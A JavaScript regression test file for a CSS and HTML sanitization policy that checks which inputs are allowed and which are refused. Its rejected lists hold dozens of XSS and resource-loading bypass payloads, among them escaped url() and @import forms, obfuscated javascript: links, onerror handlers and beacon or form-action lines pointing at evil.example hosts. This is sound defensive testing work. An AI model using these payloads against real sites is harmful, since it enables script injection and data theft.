// Regression tests for the CSS/HTML policy. The "rejected" lists are real bypasses of the earlier filter.
import test from 'node:test';
import assert from 'node:assert/strict';
import { unsafeCssReason, unsafeHtmlReason, normalizeCss, decodeEntities } from '../../src/omg/contentPolicy.js';
import { unsafeCssReason as viaProtocol } from '../../src/omg/protocol.js';
import { validateThemeCss } from '../../src/omg/safeCss.js';

const PNG = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR4nGNgYGD4DwABBAEAHnOcQAAAAABJRU5ErkJggg==';

test('the protocol module exposes the same policy functions', () => assert.equal(viaProtocol, unsafeCssReason));

test('CSS that must stay allowed', () => {
  for (const css of [
    '.a { color: red; background: linear-gradient(135deg, #123, #456); }',
    '.a { background: radial-gradient(circle, red, blue) }',
    '.a { filter: url(#blur); clip-path: url(#clip) }',
    `.a { background: url(${PNG}) }`,
    `.a { background: url("${PNG}") no-repeat }`,
    '@media (min-width: 600px) { .x { display: grid; gap: 1rem } }',
    '.a::before { content: "hello"; }',
    '@font-face { font-family: "X"; src: local("Arial"); }',
    ':root { --brand: #0af; }', '.a { transform: translate(10px, 5px) rotate(3deg); }',
    '/* a comment about colours */ .a { color: blue }',
  ]) assert.equal(unsafeCssReason(css), null, css);
});

test('REGRESSION: every way of loading an external resource from CSS is refused', () => {
  const bad = [
    'a{background:url(https://evil.example/x.png)}', 'a{background:url(http://evil/x)}', "a{background:url('//evil/x')}", 'a{background:url("//evil/x")}',
    'a{background:url(file:///C:/Users/me/secret.png)}', 'a{background:url(relative/path.png)}', 'a{background:url(  https://evil/x  )}',
    'a{background:URL(https://evil/x)}', 'a{background:Url(https://evil/x)}', 'a{background:url (https://evil/x)}',
    'a{background:url(blob:https://x/1)}', `a{background:url(data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=)}`, 'a{background:url(data:text/html;base64,PGI+)}',
    'a{background:url(data:image/png,not-base64)}', 'a{background:url(data:image/png;base64,AAAA}', 'a{background:url("https://evil/x}',
    '@import url(//evil/x.css);', '@import "https://evil/x.css";', '@IMPORT "x";', '@\\69mport "https://evil/x.css";', '@\\000069mport "https://evil/x.css";', '@\\i\\m\\p\\o\\r\\t "x";',
    'a{background:u\\72l(https://evil/x)}', 'a{background:\\75rl(https://evil/x)}', 'a{background:\\55\\52\\4c(https://evil/x)}', 'a{background:ur\\6c(https://evil/x)}', 'a{background:\\75 rl(https://evil/x)}',
    'a{background:image-set("https://evil/x" 1x)}', 'a{background:-webkit-image-set("https://evil/x" 1x)}', 'a{background:image("https://evil/x")}',
    'a{content:src("https://evil/x")}', 'a{background:cross-fade(url(#a), url(#b))}', 'a{background:element(#x)}', 'a{background:paint(worklet)}',
    'a{width:attr(data-x url)}', '@media print{a{background:url(https://evil/x)}}', '@supports (display:grid){a{background:url(//evil/x)}}',
    '@font-face{font-family:x;src:url(https://evil/font.woff2)}', 'a{cursor:url(https://evil/c.cur), auto}', 'a{list-style:url(//evil/x)}', 'a{border-image:url(//evil/x) 30}',
    'a{background:url(\n//evil/x\n)}', 'a{background:url(/*c*/https://evil/x)}',
    'a{width:expression(alert(1))}', 'a{behavior:url(x.htc)}', 'a{-moz-binding:url(x)}', 'a{background:javascript:alert(1)}', '</style><script>alert(1)</script>', '<style>a{}',
  ];
  for (const css of bad) assert.ok(unsafeCssReason(css), `ALLOWED but must be refused: ${css}`);
});

test('escape and comment obfuscation of url( never gets through (generated variants)', () => {
  const word = 'url';
  const forms = (ch) => [ch, '\\' + ch.charCodeAt(0).toString(16), '\\' + ch.charCodeAt(0).toString(16) + ' ', '\\' + ch.charCodeAt(0).toString(16).padStart(6, '0'), ch.toUpperCase()];
  let n = 0;
  for (const a of forms('u')) for (const b of forms('r')) for (const c of forms('l')) {
    const css = `x{background:${a}${b}${c}(https://evil.example/x)}`;
    assert.ok(unsafeCssReason(css), css); n++;
  }
  assert.ok(n >= 100, `tested ${n} variants of ${word}`);
});

test('normalizeCss decodes escapes and removes comments', () => {
  assert.equal(normalizeCss('@\\69mport'), '@import'); assert.equal(normalizeCss('U\\52L('), 'url('); assert.equal(normalizeCss('a/**/b'), 'ab');
});

test('HTML that must stay allowed', () => {
  for (const html of [
    '<div class="hero"><h1>Title</h1><p>Text</p></div>', '<a href="https://example.com/page">a normal link</a>', '<a href="/about" target="_blank">x</a>',
    '<img src="img/photo.png" alt="">', `<img src="${PNG}" alt="">`, '<div style="color:red;padding:4px;background:linear-gradient(red,blue)">x</div>',
    '<form action="/contact" method="post"><input name="n"></form>', '<style>.a{color:red}</style><div class="a">x</div>', '<svg viewBox="0 0 10 10"><use href="#icon"/></svg>',
    '<button type="button" class="btn">Go</button>', '<p>5 &lt; 6 &amp; 7 &gt; 3</p>',
  ]) assert.equal(unsafeHtmlReason(html), null, html);
});

test('REGRESSION: HTML that loads remote resources, runs code or hides it behind encoding is refused', () => {
  const bad = [
    '<script>alert(1)</script>', '<SCRIPT SRC=x></SCRIPT>', '<iframe src="x"></iframe>', '<object data="x"></object>', '<embed src="x">', '<base href="https://evil/">', '<meta http-equiv="refresh" content="0;url=https://evil">', '<link rel="stylesheet" href="https://evil/x.css">',
    '<img src=x onerror=alert(1)>', '<div onclick="x()">a</div>', '<svg/onload=alert(1)>', '<a\nonclick=x()>a</a>', '<img src="x"onerror="y">', '<body onload=x>',
    '<a href="javascript:alert(1)">x</a>', '<a href="JaVaScRiPt:alert(1)">x</a>', '<a href="jav&#x61;script:alert(1)">x</a>', '<a href="java&#9;script:alert(1)">x</a>', '<a href="java&#10;script:alert(1)">x</a>', '<a href="&#106;avascript:alert(1)">x</a>',
    '<a href="  javascript:alert(1)">x</a>', '<a href="java\tscript:alert(1)">x</a>', '<a href="vbscript:x">x</a>', '<a href="data:text/html;base64,PHNjcmlwdD4=">x</a>', '<a href="&Tab;javascript:x">x</a>',
    '<img src="https://evil.example/beacon.gif">', '<img src="//evil/x.gif">', '<img src="http://evil/x.gif">', '<img src="HTTPS://evil/x.gif">', '<img src="&#104;ttps://evil/x.gif">', '<img src="ht&#9;tps://evil/x.gif">',
    '<img srcset="a.png 1x, https://evil/b.png 2x">', '<video poster="https://evil/p.png"></video>', '<form action="https://evil/collect"><input name=p></form>', '<button formaction="//evil/x">go</button>',
    '<svg><image href="https://evil/x.png"/></svg>', '<svg><image xlink:href="//evil/x.png"/></svg>', '<svg><use href="https://evil/x.svg#a"/></svg>', '<div background="https://evil/x"></div>',
    '<div style="background:url(https://evil/x)">x</div>', "<div style='background:url(//evil/x)'>x</div>", '<div style="background:&#117;rl(https://evil/x)">x</div>', '<div style="background:u\\72l(https://evil/x)">x</div>',
    '<div style="width:expression(alert(1))">x</div>', '<style>a{background:url(//evil/x)}</style>', '<style>@import "https://evil/x.css";</style>', '<style>a{background:u\\72l(//evil/x)}</style>',
  ];
  for (const html of bad) assert.ok(unsafeHtmlReason(html), `ALLOWED but must be refused: ${html}`);
});

test('full-page templates may have <head> tags but not remote <link> or meta refresh', () => {
  const ok = '<!doctype html><html><head><meta charset="utf-8"><title>T</title><link rel="stylesheet" href="style.css"></head><body><p>x</p></body></html>';
  assert.equal(unsafeHtmlReason(ok, { allowHead: true }), null);
  assert.ok(unsafeHtmlReason(ok));
  assert.ok(unsafeHtmlReason('<html><head><link rel="stylesheet" href="https://evil/x.css"></head></html>', { allowHead: true }));
  assert.ok(unsafeHtmlReason('<html><head><link rel="stylesheet" href="//evil/x.css"></head></html>', { allowHead: true }));
  assert.ok(unsafeHtmlReason('<html><head><meta http-equiv="refresh" content="0;url=https://evil"></head></html>', { allowHead: true }));
  assert.ok(unsafeHtmlReason('<html><head><script src=x></script></head></html>', { allowHead: true }));
});

test('non-string input is refused', () => { assert.ok(unsafeCssReason(null)); assert.ok(unsafeCssReason(5)); assert.ok(unsafeHtmlReason(undefined)); assert.ok(unsafeHtmlReason({})); });

test('decodeEntities', () => {
  assert.equal(decodeEntities('&#106;&#x61;va&colon;'), 'java:'); assert.equal(decodeEntities('&lt;b&gt; &amp;&amp;'), '<b> &&'); assert.equal(decodeEntities('&unknownthing;'), '&unknownthing;'); assert.equal(decodeEntities('&#0;'), '\uFFFD');
});

test('theme CSS: custom properties on :root only, and values cannot load resources', () => {
  assert.equal(validateThemeCss(':root { --bg: #101820; --accent: rgb(10, 20, 30); --font: "Segoe UI", sans-serif; }').ok, true);
  for (const css of [
    ':root { --bg: url(https://evil/x) }', ':root { --bg: image-set("https://evil/x" 1x) }', ':root { --bg: image("https://evil/x") }', ':root { --bg: src("https://evil/x") }', ':root { --bg: \\75rl(x) }',
    ':root { --bg: attr(data-x) }', ':root { --bg: expression(1) }', ':root { --bg: javascript:x }', ':root { color: red }', '.a { --x: 1 }', '@import "x.css";', '@media (min-width:1px) { :root { --x: 1 } }',
  ]) assert.equal(validateThemeCss(css).ok, false, css);
});
